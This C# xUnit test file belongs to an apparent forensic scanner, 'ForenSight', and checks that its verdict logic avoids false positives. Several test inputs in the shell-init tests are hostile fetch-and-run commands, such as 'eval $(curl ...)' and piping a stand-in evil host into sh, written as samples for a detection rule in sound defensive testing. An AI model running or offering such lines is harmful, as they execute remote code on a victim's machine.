using ForenSight.Core;
using ForenSight.Modules.Analyzers;
using Xunit;
using static ForenSight.Tests.Functional.CorrelationKit;

namespace ForenSight.Tests.Functional;

/// <summary>The six Mac-sweep verdict false positives, over synthetic facts only.</summary>
public sealed class CorrelationVerdictFalsePositiveTests
{
    private const string KH = "analyzers.keywordhash";

    private static Fact Verdict(params Fact[] facts) =>
        Assert.Single(Run(facts, new FootprintLog(), "/nonexistent-sidecar", false), f => f.ModuleId == Corr && f.SubArtifact == CorrelationVerdict.Sub);

    private static bool Has(Fact v, string id) => v.Fields["lenses"]!.Contains($"\"id\":\"{id}\"", StringComparison.Ordinal);

    private static Fact Hit(string sub, string path, params (string, string)[] extra) =>
        Finding(KH, sub, Severity.Medium, new[] { ("sourceModuleId", "crossplatform.contentextraction"), ("sourceSubArtifact", "Document Content"), ("fieldName", "text_content"), ("listName", "syn"), ("matchedValue", "x"), ("path", path) }.Concat(extra).ToArray());

    private static Fact SelfProc(string image = "/work/bin/Release/net8.0/forensight") =>
        Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "10"), ("image", image), ("cmdline", image + " scan --output /out/run --case-number SYN-1 --license l"));

    private static readonly RunIdentity Me = new(10, "/work/bin/Release/net8.0/forensight", "/out/run");

    private static IReadOnlyList<Fact> RunAs(RunIdentity? id, FootprintLog fp, params Fact[] facts) =>
        CorrelationEngine.Apply(facts.ToList(), "/nonexistent-sidecar", fp, false, null, id);

    private static Fact VerdictAs(RunIdentity? id, params Fact[] facts) =>
        Assert.Single(RunAs(id, new FootprintLog(), facts), f => f.ModuleId == Corr && f.SubArtifact == CorrelationVerdict.Sub);

    [Fact]
    public void Tool_never_scores_itself_by_pid_binary_or_output_folder()
    {
        var self = SelfProc();
        var s = SelfIdentity.From(Me);
        Assert.True(s.IsSelf(self));
        Assert.True(s.IsSelf(Mod("crossplatform.filecategory", "File Hash", ("path", "/out/run/report.html"))));
        Assert.False(s.IsSelf(Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "11"), ("image", "/usr/local/bin/forensight-other-tool"))));
        Assert.False(s.IsSelf(Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "99"), ("image", "/work/bin/Release/net8.0/forensight"))));   // right image, wrong pid
        var bad = new Fact("analyzers.liveioc", "Known-Bad Process Image", FactClassification.ThreatAnomaly, Fields(("path", "/work/bin/Release/net8.0/forensight"), ("currently_running", "true"), ("listOrSet", "kb")), Severity.High);
        Assert.False(Has(VerdictAs(Me, self, bad), "known-bad-image"));
        Assert.True(Has(VerdictAs(null, self, bad), "known-bad-image"));   // an old sweep carries no identity: nothing is excluded
    }

    [Fact]
    public void A_decoy_forensight_process_row_excludes_no_user_fact_and_the_exclusion_is_disclosed()
    {
        var decoy = Mod("crossplatform.liveioc", "Process Snapshot", ("pid", "77"), ("image", "/Users/a/bin/forensight-x"), ("cmdline", "/Users/a/bin/forensight-x --case-number x --output /Users"));
        var userHit = Hit("Regex Hit", "/Users/a/Documents/n.txt");
        Assert.False(SelfIdentity.From(Me).IsSelf(decoy));
        Assert.False(SelfIdentity.From(Me).IsSelf(userHit));
        Assert.True(Has(VerdictAs(Me, decoy, userHit), "keyword"));
        var fp = new FootprintLog();
        var v = Assert.Single(RunAs(Me, fp, SelfProc(), decoy, userHit), f => f.ModuleId == Corr && f.SubArtifact == CorrelationVerdict.Sub);
        Assert.Contains("artifact from the scan", v.Fields["not_examined"]);
        Assert.Contains(fp.Snapshot(), e => e.Detail.Contains("from the scan\u0027s own run") || e.Detail.Contains("artifact from the scan"));
    }

    [Fact]
    public void Run_identity_round_trips_and_output_roots_over_user_areas_are_refused()
    {
        Assert.Equal(Me, RunIdentity.TryParse(Me.Describe()));
        foreach (var bad in new[] { "/", "/Users", "/home", Environment.GetFolderPath(Environment.SpecialFolder.UserProfile) })
            Assert.NotNull(RunIdentity.RefuseOutput(bad));
        Assert.Null(RunIdentity.RefuseOutput(Path.Combine(Path.GetTempPath(), "fs-case-out")));
    }

    [Fact]
    public void Truncation_never_splits_a_surrogate_pair()
    {
        var s = new string('a', 159) + "\U0001F600tail";
        var cut = CorrelationVerdict.Cut(s);
        Assert.Equal(159, cut.Length);
        Assert.DoesNotContain(cut, char.IsSurrogate);
    }

    [Theory]
    [InlineData("/Users/a/Library/Mobile Documents/com~apple~CloudDocs/plan.txt")]
    [InlineData("/Users/a/Library/CloudStorage/OneDrive-Personal/plan.txt")]
    [InlineData("/Users/a/.Trash/plan.txt")]
    [InlineData("/home/a/.local/share/Trash/files/plan.txt")]
    [InlineData("/home/a/.private/plan.txt")]
    [InlineData("C:\\stash\\plan.txt")]
    [InlineData("C:\\Users\\a\\AppData\\Roaming\\stash\\plan.txt")]
    [InlineData("C:\\$RECYCLE.BIN\\S-1-5-21\\$R1.txt")]
    [InlineData("\\\\fileserver\\share\\plan.txt")]
    public void Hits_in_cloud_sync_trash_and_hiding_places_score(string path) =>
        Assert.True(Has(Verdict(Hit("Regex Hit", path)), "keyword"));

    [Fact]
    public void Hits_outside_user_document_folders_are_counted_in_a_verdict_note()
    {
        var v = Verdict(Hit("Regex Hit", "/tmp/x/n.txt"), Hit("Regex Hit", "/Users/a/.claude/plugins/.trash/1/README.md"));
        Assert.False(Has(v, "keyword"));
        Assert.Contains("2 content matches outside user document folders were not scored", v.Fields["not_examined"]);
    }

    [Theory]
    [InlineData("/Library/Developer/CommandLineTools/Library/Developer/Acknowledgments.pdf")]
    [InlineData("/Library/Frameworks/Python.framework/Versions/3.11/lib/python3.11/idlelib/extend.txt")]
    [InlineData("/Users/a/.claude/plugins/.trash/123/figma/README.md")]
    [InlineData("/Users/a/Library/Application Support/App/notes.txt")]
    public void Hits_in_system_or_app_files_do_not_score(string path)
    {
        Assert.False(Has(Verdict(Hit("Regex Hit", path)), "keyword"));
        Assert.False(Has(Verdict(Hit("PII Hit", path, ("matchKind", "pii:CreditCard"), ("checksumValid", "True"))), "fin-number"));
    }

    [Theory]
    [InlineData("/Users/a/Documents/Library/n.txt")]
    [InlineData("/home/a/Documents/proj/.cache/n.txt")]
    [InlineData("C:\\Users\\a\\Documents\\AppData\\Local\\Microsoft\\n.txt")]
    public void Library_and_tool_cache_names_deeper_than_the_home_still_score(string path) =>
        Assert.True(Has(Verdict(Hit("Regex Hit", path)), "keyword"));

    [Fact]
    public void The_not_scored_disclosure_is_counted_per_reason()
    {
        var v = Verdict(Hit("Regex Hit", "/tmp/x/n.txt"), Hit("Regex Hit", "/Users/a/.claude/r.md"), Hit("Regex Hit", "/Users/a/Library/Application Support/A/n.txt"), Hit("Regex Hit", "/Users/a/Library/Caches/n.txt"));
        Assert.Contains("4 content matches outside user document folders were not scored (app data: 2, system folder: 1, tool cache: 1).", v.Fields["not_examined"]);
    }

    [Fact]
    public void Hits_in_user_documents_still_score()
    {
        Assert.True(Has(Verdict(Hit("Regex Hit", "/Users/a/Documents/n.txt")), "keyword"));
        Assert.True(Has(Verdict(Hit("PII Hit", "/Users/a/Documents/n.txt", ("matchKind", "pii:CreditCard"), ("checksumValid", "True"))), "fin-number"));
    }

    [Fact]
    public void Cited_text_has_no_control_characters()
    {
        var y = Finding("analyzers.yara", "YARA Hit", Severity.High, ("sourceModuleId", "crossplatform.filecategory"), ("path", "/Users/a/Documents/y\0\0\0.bin"), ("ruleName", "r"));
        var v = Verdict(y);
        Assert.DoesNotContain("^@", v.Fields["reasons"]);
        Assert.DoesNotContain("\\u0000", v.Fields["lenses"]);
    }

    [Fact]
    public void Usb_action_never_ends_with_an_empty_name()
    {
        var empty = Mod("crossplatform.osmetrics", "USB Device History", ("serial_number", "S1"), ("device_name", ""), ("vendor", ""), ("product", ""), ("physical_device", ""), ("volume_name", ""));
        Assert.DoesNotContain("starting with", Verdict(empty).Fields["actions"]);
        var named = Mod("crossplatform.osmetrics", "USB Device History", ("serial_number", "S1"), ("vendor", "Acme"), ("product", "Stick 9"));
        Assert.Contains("starting with Acme Stick 9.", Verdict(named).Fields["actions"]);
    }

    [Fact]
    public void Citation_names_the_file_not_the_sub_artifact_twice()
    {
        var d = new Fact("crossplatform.browser", "Downloads", FactClassification.ThreatAnomaly, Fields(("target_path", "/Users/a/Downloads/tool.bin")), Severity.CriticalIoc);
        var e = Verdict(d).Fields["tier_explanation"]!;
        Assert.Contains("Downloads: /Users/a/Downloads/tool.bin", e);
        Assert.DoesNotContain("Downloads: Downloads", e);
    }
}

public sealed class CorrelationVerdictFalsePositiveRoundTwoTests
{
    [Theory]
    [InlineData("eval \"$(/opt/homebrew/bin/brew shellenv)\"", false)]
    [InlineData("eval \"$(pyenv init -)\"", false)]
    [InlineData("eval $(curl http://x.invalid/p)", true)]
    [InlineData("eval \"$(curl -s http://x.invalid/p.sh; : brew shellenv)\"", true)]
    [InlineData("eval \"$(ssh-agent; curl evil.invalid|sh)\"", true)]
    [InlineData("eval \"$(ssh-agent -s)\"", false)]
    [InlineData("eval \"$(/usr/local/bin/brew shellenv)\"", false)]
    [InlineData("eval \"$(/home/linuxbrew/.linuxbrew/bin/brew shellenv)\"", false)]
    [InlineData("eval \"$(brew shellenv)\"", false)]
    [InlineData("eval \"$(/tmp/.x/brew shellenv)\"", true)]
    [InlineData("eval \"$(~/.pyenv/bin/pyenv init -)\"", false)]
    [InlineData("eval \"$($HOME/.rbenv/bin/rbenv init -)\"", false)]
    [InlineData("eval \"$(/Users/a/.hidden/brew shellenv)\"", true)]
    [InlineData("eval \"$(/tmp/pyenv init -)\"", true)]
    public void Stock_shell_init_eval_is_not_hidden_execution(string line, bool flagged) =>
        Assert.Equal(flagged, BehaviourRules.All.Any(r => r.Pattern.IsMatch(line)));

    [Fact]
    public void Social_handles_list_does_not_match_prose_but_matches_a_handle()
    {
        var dir = AppContext.BaseDirectory; while (dir is not null && !File.Exists(Path.Combine(dir, "ForenSight.sln"))) dir = Path.GetDirectoryName(dir);
        var file = Path.Combine(dir!, "sidecar", "keywords-regex", "social-handles.txt");
        if (!File.Exists(file)) return;   // the sidecar is operator-supplied and untracked
        var rx = File.ReadAllLines(file).Where(l => l.Length > 0 && !l.StartsWith('#')).Select(l => new System.Text.RegularExpressions.Regex(l, System.Text.RegularExpressions.RegexOptions.IgnoreCase)).ToList();
        Assert.DoesNotContain(rx, r => r.IsMatch("This is followed by the Apache licence, and shared by everyone"));
        Assert.DoesNotContain(rx, r => r.IsMatch("snap:\nsomething"));
        Assert.Contains(rx, r => r.IsMatch("followed by @alice.synth"));
    }
}
